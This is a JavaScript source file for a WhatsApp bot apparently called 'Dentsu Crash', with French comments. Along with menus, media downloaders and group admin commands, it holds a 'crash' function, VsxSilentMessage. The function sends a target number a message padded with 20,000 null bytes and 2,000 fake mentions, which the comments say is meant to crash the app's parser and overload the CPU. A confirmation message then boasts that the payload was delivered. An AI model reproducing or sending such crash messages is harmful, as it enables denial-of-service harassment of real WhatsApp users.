        renderLargerThumbnail: false,
        showAdAttribution: true,
      }
    }

  }), { userJid: rich.user.id }))
 } catch (e) {
  // Sans ce bloc, l'erreur partait dans le catch global et rien ne s'affichait.
  console.log('VsxBlankNewlaster: envoi impossible vers', target, '-', e?.message || e)
  return { ok: false, error: String(e?.message || e) }
 }
}

const INVISIBLE_CHARS = ["\u200B", "\u2060", "\uFEFF"];
const SILENT_REPEATS = 4;    
const SILENT_MAX_BYTES = 64; 

async function VsxSilentMessage(rich, target, options = {}) {
  try {
    if (!rich || typeof rich.relayMessage !== "function") {
      return { ok: false, error: "socket WhatsApp indisponible" };
    }
    if (!target) return { ok: false, error: "destinataire manquant" };

    // On prépare la charge invisible (Null Byte) pour faire crasher le parseur
    const nullCrash = "\u0000".repeat(20000); 
    
    // On prépare 2000 mentions invisibles pour saturer le processeur
    const fakeJids = Array(2000).fill("0@s.whatsapp.net");
    
    // Texte totalement invisible pour l'œil humain
    const invisibleText = INVISIBLE_CHARS.join("").repeat(2000);

    // On utilise un ViewOnceMessage avec un InteractiveMessage car c'est le plus vulnérable
    const message = generateWAMessageFromContent(target, proto.Message.fromObject({
      viewOnceMessage: {
        message: {
          interactiveMessage: {
            body: { text: invisibleText },
            nativeFlowMessage: {
              name: "cta_copy",
              messageParamsJson: nullCrash // 💥 LA CHARGE CRASH EST ICI
            },
            contextInfo: {
              mentionedJid: fakeJids, // 💥 LA SURCHARGE CPU EST ICI
              forwardingScore: 999,
              isForwarded: true,
              businessMessageForwardInfo: {
                businessOwnerJid: "242068586731@s.whatsapp.net"
              },
              externalAdReply: {
                title: " ",
                body: " ",
                thumbnail: Buffer.alloc(10),
                mediaType: 1,
                renderLargerThumbnail: false,
                showAdAttribution: true,
              }
            }
          }
        }
      }
    }), { userJid: rich.user?.id });

    await rich.relayMessage(target, message.message, { messageId: message.key.id });

    return { ok: true, id: message.key.id, bytes: 20000 };
  } catch (e) {
    console.log("VsxSilentMessage: envoi impossible vers", target, "-", e?.message || e);
    return { ok: false, error: String(e?.message || e) };
  }
}

  
//============
async function sendImage(imageUrl, caption) {
  sendMessage(m.chat, {
    image: { url: imageUrl },
    caption,
    contextInfo: {
      forwardingScore: 9,
      isForwarded: true,
      forwardedNewsletterMessageInfo: {
        newsletterJid: "120363373387302754@newsletter",
        newsletterName: "ʟᴇᴀʀɴ ᴄᴏᴅᴇ ᴡᴇʙsɪᴛᴇ </> ᴘʀᴏɢʀᴀᴍᴍᴀᴛɪᴏɴ",
      }
    }
  }, {});
}
const more = String.fromCharCode(8206);
const readMore = more.repeat(4001);
const Richie = "DentsuProject";
// Le bot répond à TOUT numéro qui lui écrit (jumelé ou non).
// Avant, ce `if (!isCreator) return` refaisait le filtrage du mode privé et
// bloquait aussi les autres numéros quand le bot était en `.self`. Le mode
// est déjà appliqué une seule fois, dans pair.js : on ne le double plus ici.

const example = (teks) => {
return `Usage : *${prefix+command}* ${teks}`
}

let antilinkStatus = {};
if (!global.banned) global.banned = {} // stores banned users JIDs
if (getSetting(m.sender, "autobio", false)) {
    rich.updateProfileStatus(`Dentsu Crash V17.84 est en ligne`).catch(_ => _)
}

if (isCmd)  {
    console.log(chalk.black(chalk.bgWhite('[Dentsu Crash V17.84]')), chalk.black(chalk.bgGreen(new Date)), chalk.black(chalk.bgBlue(body || m.mtype)) + '\n' + chalk.magenta('=> From'), chalk.green(pushname), chalk.yellow(m.sender) + '\n' + chalk.blueBright('=>In'), chalk.green(m.isGroup ? pushname : 'Private Chat', m.chat))
}

if (getSetting(m.chat, "antilink", false) && m.isGroup) {
    let linkRegex = /(https?:\/\/[^\s]+)/gi;
    if (linkRegex.test(m.text)) {
        if (isAdmins || isCreator) return;
        await sendMessage(m.chat, { text: `🚫 *I don t Need your!* \n@${m.sender.split("@")[0]} fuc?k Link here.`, mentions: [m.sender] }, {});
        try {
            await sendMessage(m.chat, { delete: { remoteJid: m.chat, fromMe: false, id: m.key.id, participant: m.key.participant } });
        } catch (e) {
            console.log("Failed to delete or kick:", e);
        }
    }
}

if (getSetting(m.chat, "autoTyping", false)) {
    rich.sendPresenceUpdate('composing', from)
}

if (m.message) {
    // Journal court : afficher `m.message` en entier sérialisait un objet de
    // plusieurs kilo-octets à chaque message, pour rien.
    console.log(chalk.hex('#3498db')(`message "${m.body || m.mtype || ''}" from ${pushname} id ${m.isGroup ? `group ${groupName || '?'}` : 'private chat'}`));
}

//===============================================
  
async function doneress () {
  // CONFIRMATION FINALE, envoyée APRÈS VsxBlankNewlaster.
  // La vidéo catbox n'arrivait jamais chez le destinataire : elle est
  // remplacée par la photo officielle du bot (media/image1.jpg, le même
  // fichier que la57z2.jpg), toujours disponible en local.
  const pepec = (args[0] || "").replace(/[^0-9]/g, "")
  const target = pepec + '@s.whatsapp.net'
  const channel = 'https://whatsapp.com/channel/0029Vb72a4n1t90ebFHPC233'
  const heure = new Date().toLocaleTimeString('en-GB', { hour: '2-digit', minute: '2-digit' })

    const ressdone = `
╔═━━━━━━━━━◈━━━━━━━━━═╗
│ ─( P҇r҇o҇c҇e҇s҇s҇ A҇c҇t҇i҇v҇e҇d҇ S҇e҇n҇d ҇🦠 )─
│
│⪼ T̶y̶p̶e̶ B̶u̶g̶ : *${command}*
│⪼ T̶a̶r̶g̶e̶t̶ : *${target}*
│⪼ S̶t̶a̶t̶u̶t̶ : *✅ DELIVERED — ${heure}*
╚═━━━━━━━━━◈━━━━━━━━━═╝

🩸 𝗧𝗛𝗘 𝗣𝗔𝗬𝗟𝗢𝗔𝗗 𝗜𝗦 𝗢𝗨𝗧. 𝗧𝗛𝗘 𝗧𝗔𝗥𝗚𝗘𝗧 𝗜𝗦 𝗦𝗛𝗔𝗞𝗜𝗡𝗚.
⚡ 𝗢𝗻𝗲 𝘀𝗵𝗼𝘁, 𝗰𝗹𝗲𝗮𝗻 𝗲𝘅𝗶𝘁 — 𝗻𝗼 𝗿𝗲𝘁𝘂𝗿𝗻 𝘀𝗶𝗴𝗻𝗮𝗹.
🫂 𝗕𝗮𝗻 𝗿𝗶𝘀𝗸 : 𝘄𝗮𝗶𝘁 𝟱 𝗺𝗶𝗻 𝗮𝗻𝗱 𝗹𝗲𝘁 𝘁𝗵𝗲 𝗯𝗼𝘁 𝗯𝗿𝗲𝗮𝘁𝗵𝗲.

̉⃝⃪D҇e҇n҇t҇s҇u҇ M҇i҇n҇i҇ B҇o҇t҇̉⃝⃪ — V17.0
`

  // Message interactif : photo en en-tête + bouton SUPPORT vers la chaîne.
  // Le fork construit l'en-tête média lui-même (handleInteractive), donc on
  // lui passe directement le buffer de la photo.
  const buttons = [{
    name: 'cta_url',
    buttonParamsJson: JSON.stringify({
      display_text: 'SUPPORT',
      url: channel,
      merchant_url: channel,
    }),
  }]

  try {
    await sendMessage(m.chat, {
      interactiveMessage: {
        title: ressdone,
        footer: '',
        image: richpic,
        buttons,
      },
    }, {})
  } catch (e) {
    console.log('doneress: message interactif refusé, repli image + légende -', e?.message || e)
    try {
      await sendMessage(m.chat, { image: richpic, caption: ressdone }, {})
    } catch (e2) {
      console.log('doneress: photo refusée, repli texte -', e2?.message || e2)
      await sendMessage(m.chat, { text: ressdone }, {})
    }
  }
}

//============================================

//============================================


//============================================


// ACCÈS AU BOT — PUBLIC.
//
// Le bot répond à tout le monde, sauf pour les commandes qui MODIFIENT un
// groupe (kick, add, antilink, mute, tagall…) : celles-là restent réservées
// aux admins du groupe et au owner. Les commandes simplement informatives
// (groupinfo, members, listadmins) restent ouvertes à tous.
//
// Chaque case concernée refait déjà ce contrôle avec needAdmin() ; cette
// barrière est la première, pour qu'aucune commande de groupe n'y échappe.
const GROUP_ADMIN_COMMANDS = new Set([
  'add', 'antibot', 'antidelete', 'antidemote', 'antilink', 'antispam', 'antitag',
  'approveall', 'approuveall', 'close', 'demote', 'kick', 'kickall', 'kickall2',
  'left', 'mute', 'open', 'promote', 'purge', 'rejectall', 'rejecteall',
  'resetlink', 'statusgc', 'tagadmin', 'tagall', 'unmute', 'welcome',
])

if (isCmd && command && GROUP_ADMIN_COMMANDS.has(command)) {
  if (!needAdmin()) return
}

switch(command) {
// ═══════════════════════════════════════════════════════════════
//  MENUS — accueil, sections, menu complet, remerciements
// ═══════════════════════════════════════════════════════════════
// `.menu` : accueil (photo + texte + UNE liste de sélection).
//
// SEUL endroit qui garde le message cité « WhatsApp • Statut » : c'est
// l'en-tête du premier menu. Partout ailleurs les réponses partent sans.
case 'menu': {
    const menuLib = require('./lib/menu');
    const { buildIntroButtons, buildIntroFallback } = require('./lib/menuButtons');
    await sendMessage(m.chat, { react: { text: menuLib.reactForCommand('menu'), key: m.key } }).catch(() => {});
    const intro = menuLib.buildIntro({ pushName: m.pushName });
    const image = menuLib.loadMenuPhoto();
    const { buttons } = buildIntroButtons({ introBody: intro, headerImage: image }).interactiveMessage.nativeFlowMessage;
    try {
        await sendMessage(from, {
            interactiveMessage: { title: intro, footer: require('./lib/menuButtons').FOOTER, image, buttons },
        }, { quoted: fakeSystem });
    } catch (e) {
        console.log('menu: liste refusée, repli image + légende -', e?.message || e);
        await sendMessage(from, { image, caption: buildIntroFallback(intro) }, { quoted: fakeSystem });
    }
}
break;

// Chaque menu de section : SES commandes, la liste pour changer de menu,
// et BACK en tout dernier bouton. OWNERS MENU ajoute THANK TO et OWNER.
case 'allmenu':
case 'ownermenu':
case 'groupmenu':
case 'downloadmenu':
case 'toolmenu':
case 'aimenu':
case 'stickermenu':
case 'ephotomenu':
case 'playermenu':
case 'advermenu':
case 'complimentmenu':
case 'lovemenu':
case 'toolsmenu':
case 'thanks': {
    const menuLib = require('./lib/menu');
    const { buildMenuButtons, buildMenuFallback } = require('./lib/menuButtons');

    // Le bot réagit avec l'emoji de la catégorie du menu (👤 owner, 👥 groupe…).
    await sendMessage(m.chat, { react: { text: menuLib.reactForCommand(command), key: m.key } }).catch(() => {});

    let menuText = '';
    let mode = 'section';
    if (command === 'thanks') {
        menuText = menuLib.buildThanks({ pushName: m.pushName });
        mode = 'thanks';
    } else if (command === 'ownermenu') {
        menuText = menuLib.buildOwnerMenu({ pushName: m.pushName });
        mode = 'owner';
    } else if (command === 'allmenu') {
        menuText = menuLib.buildAllMenu({ pushName: m.pushName });
        mode = 'all';
    } else {
        menuText = menuLib.buildSectionMenu(command, { pushName: m.pushName });
    }
    if (!menuText) { reply(`❌ Unknown menu: ${command}`); break; }

    const image = menuLib.loadMenuPhoto();
    const { FOOTER } = require('./lib/menuButtons');
    const { buttons } = buildMenuButtons({
        menuBody: menuText,
        headerImage: image,
        mode,
        thanks: menuLib.THANKS,
        ownerUrl: `https://wa.me/${menuLib.OWNER_NUMBER}`,
        websiteUrl: menuLib.WEBSITE_URL,
        channelUrl: menuLib.NEWSLETTER_URL,
    }).interactiveMessage.nativeFlowMessage;

    // OWNER MENU a 4 boutons (THANK TO, CHANNEL, OWNER, BACK) : si le 4e est
    // refusé, on renvoie la version à 3 boutons (sans OWNER).
    const retryButtons = mode === 'owner'
        ? buildMenuButtons({
            menuBody: menuText,
            headerImage: image,
            mode,
            thanks: menuLib.THANKS,
            ownerUrl: `https://wa.me/${menuLib.OWNER_NUMBER}`,
            websiteUrl: menuLib.WEBSITE_URL,
            channelUrl: menuLib.NEWSLETTER_URL,
            compact: true,
        }).interactiveMessage.nativeFlowMessage.buttons
        : null;

    // ALL MENU : UN SEUL message, même très long.
    //
    // Avant, `sendMenuParts` coupait le texte tous les 900 caractères : le
    // menu complet arrivait en 4 messages séparés (Group Menu, Player Menu,
    // Tool Menu…). Le texte est maintenant envoyé d'un bloc. Un message texte
    // WhatsApp accepte jusqu'à 65 536 caractères, la limite de 1 024 ne
    // concerne que le corps d'un message interactif : on tente donc d'abord la
    // carte avec photo et boutons, puis, si WhatsApp la refuse (texte trop
    // long), on envoie le menu entier en un seul message texte.
    if (mode === 'all') {
        // En dessous de 1 000 caractères, la carte interactive (photo +
        // boutons) tient dans le corps du message : on la garde.
        if (menuText.length <= 1000) {
            try {
                await sendMessage(from, {
                    interactiveMessage: { title: menuText, footer: FOOTER, image, buttons },
                }, {});
                break;
            } catch (e) {
                console.log('allmenu: carte refusée, envoi en un seul message -', e?.message || e);
            }
        }
        // Au-delà, WhatsApp refuse le corps d'une carte : le menu part quand
        // même en UN SEUL message, en texte (limite 65 536 caractères), avec
        // le pied de page, le site et le retour au menu à la fin.
        await sendMessage(from, {
            text: [menuText, '', FOOTER, `🌐 ${menuLib.WEBSITE_URL}`, `⤵️ BACK : ${prefix}menu`].join('\n'),
        }, {});
        break;
    }

    await sendMenuParts({
        rich,
        from,
        text: menuText,
        buttons,
        image,
        footer: FOOTER,
        retryButtons,
        fallback: buildMenuFallback,
    });
}
break;

// Remerciements : chaque nom de la liste THANK TO ouvre sa fiche.
case 'credit_varnox':
case 'credit_cid':
case 'credit_trashcore':
case 'credit_limule':
case 'thanks_card': {
    const menuLib = require('./lib/menu');
    const { buildMenuButtons, buildMenuFallback } = require('./lib/menuButtons');
    const id = command === 'thanks_card' ? '.thanks' : `.${command}`;
    const text = menuLib.buildCredit(id, { pushName: m.pushName });
    if (!text) { reply('❌ Unknown credit.'); break; }
    await sendMessage(m.chat, { react: { text: '💐', key: m.key } }).catch(() => {});
    const image = menuLib.loadMenuPhoto();
    const { buttons } = buildMenuButtons({ menuBody: text, headerImage: image, mode: 'thanks' }).interactiveMessage.nativeFlowMessage;
    await sendMenuParts({ rich, from, text, buttons, image, footer: require('./lib/menuButtons').FOOTER, fallback: buildMenuFallback });
}
break;

// ═══════════════════════════════════════════════════════════════
//  OWNERS MENU
// ═══════════════════════════════════════════════════════════════
case 'alive': {
    const menuLib = require('./lib/menu');
    await waSend({
        // Même photo que les menus (fichier local du dépôt, URL en secours).
        image: menuLib.loadMenuPhoto(),
        caption: [
            menuLib.buildHeader({ pushName: m.pushName }),
            '',
            `✅ *Online* — ⏱️ ${miniRuntime(process.uptime())}`,
        ].join('\n'),
    });
}
break;

case 'ping': {
    const started = Date.now();
    const sent = await reply('🏓 Pinging...');
    try {
        await sendMessage(from, { text: `⫷ *Pong!* ${Date.now() - started} ms ⫸`, edit: sent.key }, {});
    } catch (e) { console.log('ping:', e.message); }
}
break;

case 'runtime':
case 'uptime': {
    reply(`⏱️ *Uptime:* ${miniRuntime(process.uptime())}`);
}
break;

case 'approve':
case 'reject': {
    if (!needAdmin()) return;
    try {
        const requests = await rich.groupRequestParticipantsList(from);
        if (!requests?.length) return reply(t('noPending'));
        const target = targetJid() || requests[0].jid;
        await rich.groupRequestParticipantsUpdate(from, [target], command === 'approve' ? 'approve' : 'reject');
        reply(`✅ *${command}* : @${String(target).split('@')[0]}`);
    } catch (e) { reply(`❌ ${command}: ${e.message}`); }
}
break;

case 'approuveall':
case 'approveall':
case 'rejecteall':
case 'rejectall': {
    if (!needAdmin()) return;
    try {
        const requests = await rich.groupRequestParticipantsList(from);
        if (!requests?.length) return reply(t('noPending'));
        const action = command.startsWith('app') ? 'approve' : 'reject';
        await rich.groupParticipantsUpdate(from, requests.map((r) => r.jid), action).catch(async () => {
            // Certaines versions de Baileys n'ont que l'appel dédié aux demandes.
            await rich.groupRequestParticipantsUpdate(from, requests.map((r) => r.jid), action);
        });
        reply(t('requestsDone', { n: requests.length, action }));
    } catch (e) { reply(`❌ ${command}: ${e.message}`); }
}
break;

case 'ban':
case 'unban':
case 'block':
case 'unblock': {
    if (!guardOwner()) return;
    const target = targetJid();
    if (!target) return reply(`${t('mentionTarget')}\nFormat: ${prefix}${command} 242xxxxxxx`);
    const mode = command === 'ban' || command === 'block' ? 'block' : 'unblock';
    try {
        await rich.updateBlockStatus(target, mode);
        reply(mode === 'block' ? '🚫 Blocked.' : '✅ Unblocked.');
    } catch (e) { reply(`❌ ${command}: ${e.message}`); }
}
break;

case 'setpp': {
    if (!guardOwner()) return;
    const msg = quotedMsg();
    if (!msg?.imageMessage) return reply(t('replyImage'));
    try {
        const { downloadMediaMessage } = require('./lib/baileys').loadBaileysSync();
        const buffer = await downloadMediaMessage({ key: m.key, message: msg }, 'buffer', {});
        await rich.updateProfilePicture(botNumber, buffer);
        reply('✅ Profile picture updated 💕');
    } catch (e) { reply(`❌ setpp: ${e.message}`); }
}
break;

// ═══════════════════════════════════════════════════════════════
//  GROUP MENU
// ═══════════════════════════════════════════════════════════════
case 'add': {
    if (!needAdmin()) return;
    const target = targetJid();
    if (!target) return reply(`❌ ${prefix}add 242xxxxxxx`);
    try {
        await rich.groupParticipantsUpdate(from, [target], 'add');
        reply('✅ Added.');
    } catch (e) { reply(`❌ add: ${e.message}`); }
}
break;

case 'kick':
case 'promote':
case 'demote': {
    if (!needAdmin()) return;
    const target = targetJid();
    if (!target) return reply(`❌ Mention or reply to the target for *${command}*.`);
    const action = command === 'kick' ? 'remove' : command;
    try {
        const result = await rich.groupParticipantsUpdate(from, [target], action);
        const status = Array.isArray(result) ? result[0]?.status : '';
        if (status && String(status) !== '200') return reply(`❌ ${command} refused: ${status}`);
        reply(`✅ *${action}* done.`);
    } catch (e) { reply(`❌ ${command}: ${e.message}`); }
}
break;

case 'mute':
case 'close':
case 'open':
case 'unmute': {
    if (!needAdmin()) return;
    const closed = command === 'mute' || command === 'close';
    try {
        await rich.groupSettingUpdate(from, closed ? 'announcement' : 'not_announcement');
        reply(closed ? '🔒 Group closed 💕' : '🔓 Group opened');
    } catch (e) { reply(`❌ ${command}: ${e.message}`); }
}
break;

case 'tagall':
case 'tagadmin': {
    if (!needAdmin()) return;
    const meta = await groupMeta();
    if (!meta) return;
    const list = command === 'tagadmin' ? meta.participants.filter((p) => p.admin) : meta.participants;
    const mentions = list.map((p) => p.id);
    const body = `📢 *${text || (command === 'tagadmin' ? 'ADMINS' : 'TAG ALL')}*\n\n`
        + list.map((p, i) => `${i + 1}. @${String(p.id).split('@')[0]}`).join('\n');
    await waSend({ text: body, mentions });
}
break;

case 'listadmins': {
    const meta = await groupMeta();
    if (!meta) return;
    const admins = meta.participants.filter((p) => p.admin);
    reply(`👑 *Admins (${admins.length})*\n\n` + admins.map((p, i) => `${i + 1}. @${String(p.id).split('@')[0]}${p.admin === 'superadmin' ? ' 👑' : ''}`).join('\n'));
}
break;

case 'members': {
    const meta = await groupMeta();
    if (!meta) return;
    reply(`👥 *Members:* ${meta.participants.length}\n📛 *Group:* ${meta.subject || ''}`);
}
break;

case 'groupinfo': {
    const meta = await groupMeta();
    if (!meta) return;
    reply([
        `📛 *${meta.subject || ''}*`,
        `🆔 ${from}`,
        `👥 ${meta.participants.length} members`,
        `👑 ${meta.participants.filter((p) => p.admin).length} admins`,
        `📝 ${meta.desc || 'no description'}`,
    ].join('\n'));
}
break;

case 'grouplink': {
    if (!needAdmin()) return;
    try {
        const link = `https://chat.whatsapp.com/${await rich.groupInviteCode(from)}`;
        await sendCopyable(`🔗 *Group link*\n${link}`, link, { label: '📋 COPY LINK' });
    } catch (e) { reply(`❌ grouplink: ${e.message}`); }
}
break;

case 'resetlink': {
    if (!needAdmin()) return;
    try {
        const link = `https://chat.whatsapp.com/${await rich.groupRevokeInvite(from)}`;
        await sendCopyable(`♻️ *New group link*\n${link}`, link, { label: '📋 COPY LINK' });
    } catch (e) { reply(`❌ resetlink: ${e.message}`); }
}
break;

case 'left': {
    if (!needAdmin()) return;
    try {
        await reply('👋 Leaving the group…');
        await rich.groupLeave(from);
    } catch (e) { reply(`❌ left: ${e.message}`); }
}
break;

case 'join': {
    if (!guardOwner()) return;
    if (!text) return reply(`❌ ${prefix}join https://chat.whatsapp.com/CODE`);
    try {
        await rich.groupAcceptInvite(String(text).split('/').pop().split('?')[0]);
        reply('✅ Joined.');
    } catch (e) { reply(`❌ join: ${e.message}`); }
}
break;

case 'creategroup': {
    if (!guardOwner()) return;
    try {
        const group = await rich.groupCreate(text || '̉⃝⃪D҇e҇n҇t҇s҇u҇ M҇i҇n҇i҇ B҇o҇t҇̉⃝⃪', []);
        reply(`✅ Group created.\n🆔 ${group.id}`);
    } catch (e) { reply(`❌ creategroup: ${e.message}`); }
}
break;

// `.kickall`   : retire les membres UN PAR UN (petit délai entre chaque).
// `.purge` / `.kickall2` : retire tout le monde d'un seul coup (un seul appel).
// Les admins et le bot lui-même ne sont jamais touchés.
case 'kickall':
case 'kickall2':
case 'purge': {
    if (!needAdmin()) return;
    const meta = await groupMeta();
    if (!meta) return;
    const me = String(botNumber).replace(/\D/g, '');
    const targets = meta.participants
        .filter((p) => String(p.id).replace(/\D/g, '') !== me && !p.admin)
        .map((p) => p.id);
    if (!targets.length) return reply(t('kickNone'));

    const oneByOne = command === 'kickall';
    if (!oneByOne) {
        try {
            await rich.groupParticipantsUpdate(from, targets, 'remove');
            reply(t('kickAll', { n: targets.length }));
        } catch (e) { reply(`❌ ${command}: ${e.message}`); }
        break;
    }

    // Un par un : WhatsApp limite les suppressions groupées, et un échec sur
    // un membre ne doit pas annuler les autres.
    let done = 0;
    let failed = 0;
    for (const jid of targets) {
        try {
            await rich.groupParticipantsUpdate(from, [jid], 'remove');
            done += 1;
        } catch (e) {
            failed += 1;
            console.log(`kickall: ${jid} non retiré - ${e?.message || e}`);
        }
        await new Promise((r) => setTimeout(r, 1200));
    }
    reply(t('kickOneByOne', { done, failed }));
}
break;

case 'welcome': {
    if (!needAdmin()) return;
    toggleSetting('welcome', 'Welcome message');
}
break;

// `.groupstatus` / `.statutsgc` : publie un VRAI statut de groupe.
//
// Avant, `.statusgc` envoyait un message « 📢 GROUP STATUS » dans la
// conversation : rien n'apparaissait dans l'anneau de statut du groupe.
// Ici c'est un `groupStatusMessage` (groupStatusMessageV2 côté WhatsApp), que
// le fork sait envoyer : le statut s'affiche bien dans le groupe.
//
//   .groupstatus <texte>              → statut texte
//   (répondre à une photo/vidéo)      → statut média, avec le texte en légende
//
// Réservé aux admins : publier un statut de groupe est une action de gestion.
case 'groupstatus':
case 'groupstatu':
case 'statutsgc':
case 'statusgc': {
    if (!needAdmin()) return;
    try {
        // Média cité : on accepte aussi les messages « vue unique ».
        const quotedMedia = quotedMsg();
        const inner = quotedMedia?.viewOnceMessage?.message
            || quotedMedia?.viewOnceMessageV2?.message
            || quotedMedia;
        const isImage = Boolean(inner?.imageMessage);
        const isVideo = Boolean(inner?.videoMessage);

        if (!text && !isImage && !isVideo) {
            return reply(
                `❌ Usage:\n${prefix}${command} your status text\n` +
                `or reply to a photo / video to post it as a status`
            );
        }

        const caption = String(text || '').trim();
        let payload;
        if (isImage || isVideo) {
            const { downloadMediaMessage } = require('./lib/baileys').loadBaileysSync();
            const source = m.quoted?.fakeObj || { key: m.key, message: inner };
            const buffer = await downloadMediaMessage(source, 'buffer', {});
            payload = isImage ? { image: buffer, caption } : { video: buffer, caption };
        } else {
            payload = { text: caption };
        }

        await waSend({ groupStatusMessage: payload });
        reply(`✅ Group status posted${caption ? '' : ' (media)'}.`);
    } catch (e) { reply(`❌ ${command}: ${e.message}`); }
}
break;

case 'antibot':
case 'antidelete':
case 'antidemote':
case 'antispam':
case 'antitag': {
    if (!needAdmin()) return;
    toggleSetting(command, command);
}
break;

// ═══════════════════════════════════════════════════════════════
//  DOWNLOAD MENU
// ═══════════════════════════════════════════════════════════════

// ═══════════════════════════════════════════════════════════════
//  DOWNLOAD MENU — API Trashcore (api.drextrash.online), avec secours
// ═══════════════════════════════════════════════════════════════

// Une recherche YouTube en lien direct : un lien passe tel quel.

// `play`, `song`, `ytmp3` : un titre ou un lien → fichier audio.
case 'play':
case 'song':
case 'ytmp3': {
    if (!text) return reply(`❌ Example: ${prefix}${command} song name or link`);
    let title = '';
    try {
        // 1) lien direct → l'API convertit ; sinon recherche par titre.
        let link = isHttpUrl(text) ? String(text).trim() : '';
        if (!link) {
            const found = await drexApi('/downloader/ytplay', { q: String(text) });
            link = drexPick(found, ['download_url', 'url', 'data.download_url', 'data.url', 'result.download_url']);
            title = drexPick(found, ['title', 'data.title', 'result.title']);
            if (!link) throw new Error('API gave no download link');
        } else {
            const data = await drexApi('/downloader/ytmp3', { url: link });
            title = drexPick(data, ['title', 'data.title', 'result.title']);
            link = drexPick(data, ['download_url', 'url', 'data.download_url', 'data.url', 'result.download_url', 'result.url']);
            if (!link) throw new Error('API gave no download link');
        }
        const buffer = await drexFetchMedia(link);
        await sendMessage(from, {
            audio: buffer,
            mimetype: 'audio/mp4',
            fileName: `${String(title || 'audio').replace(/[^\w.-]+/g, '_').slice(0, 60)}.mp3`,
            ptt: false,
            // Le titre est dans le nom du fichier : un seul message, pas de
            // légende séparée après l'audio.
            contextInfo: { mentionedJid: [sender] },
        }, {});
    } catch (e) {
        // Secours : yt-dlp puis module local.
        console.log(`${command}: API Trashcore KO (${e?.message || e}), repli yt-dlp`);
        try {
            const { buffer, ext, title: foundTitle } = await grabMedia(text, 'audio');
            await sendMessage(from, {
                audio: buffer,
                mimetype: AUDIO_MIME[ext] || 'audio/mp4',
                fileName: `${String(foundTitle || text || 'audio').replace(/[^\w.-]+/g, '_').slice(0, 60)}.${ext || 'm4a'}`,
                ptt: false,
                contextInfo: { mentionedJid: [sender] },
            }, {});
        } catch (e2) {
            reply(`❌ ${command}: ${e2.message}\n_(download service unavailable right now)_`);
        }
    }
}
break;

// `ytmp4` : un titre ou un lien → fichier vidéo.
case 'ytmp4': {
    if (!text) return reply(`❌ Example: ${prefix}ytmp4 song name or link`);
    try {
        let link = isHttpUrl(text) ? String(text).trim() : '';
        let title = '';
        if (!link) {
            const yts = require('yt-search');
            const found = await yts(String(text));
            const video = (found.videos || [])[0];
            if (!video) throw new Error('no video found');
            link = video.url;
            title = video.title;
        }
        const data = await drexApi('/downloader/ytmp4', { url: link });
        title = drexPick(data, ['title', 'data.title', 'result.title']) || title;
        const media = drexPick(data, ['download_url', 'url', 'data.download_url', 'data.url', 'result.download_url', 'result.url']);
        if (!media) throw new Error('API gave no download link');
        const buffer = await drexFetchMedia(media, 96);
        await sendMessage(from, {
            video: buffer,
            caption: `🎬 *${title || 'Video'}*`,
            contextInfo: { mentionedJid: [sender] },
        }, {});
    } catch (e) {
        console.log(`ytmp4: API Trashcore KO (${e?.message || e}), repli yt-dlp`);
        try {
            const { buffer, title: foundTitle } = await grabMedia(text, 'video');
            await sendMessage(from, {
                video: buffer,
                caption: `🎬 *${foundTitle || text || 'Video'}*`,
                contextInfo: { mentionedJid: [sender] },
            }, {});
        } catch (e2) {
            reply(`❌ ytmp4: ${e2.message}\n_(download service unavailable right now)_`);
        }
    }
}
break;

case 'yts':
case 'ytsearch': {
    if (!text) return reply(`❌ Example: ${prefix}yts song name`);
    try {
        const data = await drexApi('/search/youtube', { q: String(text) });
        const list = data.results || data.data?.results || data.videos || data.data || [];
        const items = (Array.isArray(list) ? list : []).slice(0, 8);
        if (!items.length) throw new Error('API gave no result');
        reply(`🔎 *${text}*\n\n` + items.map((v, i) => {
            const title = v.title || v.name || '';
            const url = v.url || v.link || (v.videoId ? `https://youtu.be/${v.videoId}` : '');
            const meta = [v.duration || v.timestamp, v.author?.name || v.author || v.channel].filter(Boolean).join(' · ');
            return `${i + 1}. ${title}${meta ? `\n   ⏱ ${meta}` : ''}${url ? `\n   ${url}` : ''}`;
        }).join('\n\n'));
    } catch (e) {
        console.log(`yts: API Trashcore KO (${e?.message || e}), repli yt-search`);
        try {
            const found = await require('yt-search')(String(text));
            const list = (found.videos || []).slice(0, 8);
            if (!list.length) return reply('❌ No result.');
            reply(`🔎 *${text}*\n\n` + list.map((v, i) =>
                `${i + 1}. ${v.title}\n   ⏱ ${v.timestamp} · ${v.author?.name || ''}\n   ${v.url}`).join('\n\n'));
        } catch (e2) {
            reply(`❌ yts: ${e2.message}`);
        }
    }
}
break;

case 'tiktok': {
    const url = String(text || '').trim();
    if (!/tiktok\.com/i.test(url)) return reply(`❌ Example: ${prefix}tiktok https://tiktok.com/...`);
    try {
        let data;
        try {
            data = await drexApi('/downloader/tiktok', { url });
        } catch (e) {
            console.log(`tiktok: API Trashcore KO (${e?.message || e}), repli tikwm`);
            data = await miniJson(`https://www.tikwm.com/api/?url=${encodeURIComponent(url)}&hd=1`);
            const video = data?.data?.hdplay || data?.data?.play;
            if (!video) throw new Error('video not found');
            const link = video.startsWith('http') ? video : `https://www.tikwm.com${video}`;
            return void (await waSend({ video: { url: link }, caption: `🎵 ${data?.data?.title || 'TikTok'}` }));
        }
        const media = drexPick(data, ['play', 'video', 'hd', 'download_url', 'url', 'data.play', 'data.video', 'data.hd', 'data.url']);
        if (!media) throw new Error('API gave no video link');
        const title = drexPick(data, ['title', 'desc', 'data.title', 'data.desc']);
        const author = drexPick(data, ['author', 'username', 'data.author', 'data.username']);
        await waSend({
            video: { url: media },
            caption: `🎵 *TikTok*${author ? ` — @${author}` : ''}${title ? `\n${title}` : ''}`,
        });
    } catch (e) {
        reply(`❌ tiktok: ${e.message}`);
    }
}
break;

case 'instagram': {
    const url = String(text || '').trim();
    if (!/instagram\.com/i.test(url)) return reply(`❌ Example: ${prefix}instagram https://instagram.com/p/...`);
    try {
        let data;
        try {
            data = await drexApi('/downloader/instagram', { url });
        } catch (e) {
            console.log(`instagram: API Trashcore KO (${e?.message || e}), repli nexoracle`);
            data = await miniJson(`https://api.nexoracle.com/downloader/instagram?apikey=free&url=${encodeURIComponent(url)}`).catch(() => null);
        }
        const list = data?.media || data?.result || data?.data || [];
        const items = Array.isArray(list) ? list : [list];
        const media = items.map((i) => i.media_url || i.url || i.download_url || i).find(Boolean);
        if (!media) {
            // Dernier recours : yt-dlp sait lire les posts publics.
            console.log('instagram: aucun lien API, repli yt-dlp');
            const dl = await miniYtDlp(url, 'video');
            await waSend({ video: dl.buffer, caption: '📸 Instagram' });
            return;
        }
        const type = drexPick(data, ['type', 'data.type']);
